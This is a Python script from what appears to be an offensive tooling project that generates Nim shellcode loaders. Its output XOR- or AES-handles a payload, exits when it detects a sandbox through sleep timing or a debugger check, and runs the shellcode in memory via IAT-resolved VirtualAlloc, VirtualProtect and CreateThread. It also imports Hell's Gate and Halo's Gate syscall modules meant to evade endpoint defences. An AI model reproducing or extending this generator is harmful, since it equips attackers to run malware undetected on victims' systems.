import modules.cypher as cypher
import modules.dll as dll
import modules.halos_gate as halos_gate
import modules.hells_gate as hells_gate
import modules.iat as iat

def add_import():
    return"""
import winim
import times
import os
    """

def generate_main_function(evasion_options,encryption_options):

    main=["proc Main() ="]
    
    if encryption_options["xor"]:
        main.extend(["  let shellcode_decrypted = xor_tab(shellcode)"]),
    elif encryption_options["aes"]:
        main.extend([
            "  # Configuration AES",
            "  var iv = initial_vector()",
            "  var key = generate_key()",
            "  var tag: array[16, byte]",
            "  var shellcode_enc: array[shellcode.len, byte]",
            "  ",
            "  # Chiffrement",
            "  var ctx: GCM[aes256]",
            "  ctx.init(key, iv, @[])",
            "  ctx.encrypt(shellcode, shellcode_enc)",
            "  ctx.getTag(tag)",
            "  ctx.clear()",
            ""
        ])

    if evasion_options["bypass"]:
            main.extend([
                "  let time_to_wait = 2.0",
                "  let start = epochTime()",
                "  sleep(int(time_to_wait * 1000))",
                "  let now = epochTime()",
                "  if now - start < time_to_wait:",
                "    quit(0)",
                "  discard check_debbuging()"
                ])
  
    if evasion_options["iat"] and not evasion_options["dll"]:
        main.extend([
            f"  let kernel32 = LoadLibraryA(\"kernel32.dll\")",
            "",
            f"  let allocated = iat_VirtualAlloc(kernel32, shellcode.len)",
            "",
            f"  copyMem(allocated, unsafeAddr shellcode[0], shellcode.len)",
            "",
            "  var oldProtect: DWORD",
            f"  discard iat_VirtualProtect(kernel32,allocated, cast[SIZE_T](shellcode.len), PAGE_EXECUTE_READ, addr oldProtect)",
            "",
            "  var threadId: DWORD",
            "  let thread = iat_CreateThread(kernel32,addr threadId,cast[LPTHREAD_START_ROUTINE](allocated))",
            "",
            "  if thread == 0:",
            "    echo \"Thread creation failed\"",
            "    quit(1)",
            "",
            "  discard WaitForSingleObject(thread, INFINITE)",
            "  discard CloseHandle(thread)"
        ])

    main.extend([
            "",
            "when isMainModule:",
            "  Main()"
        ])
    return "\n".join(main)


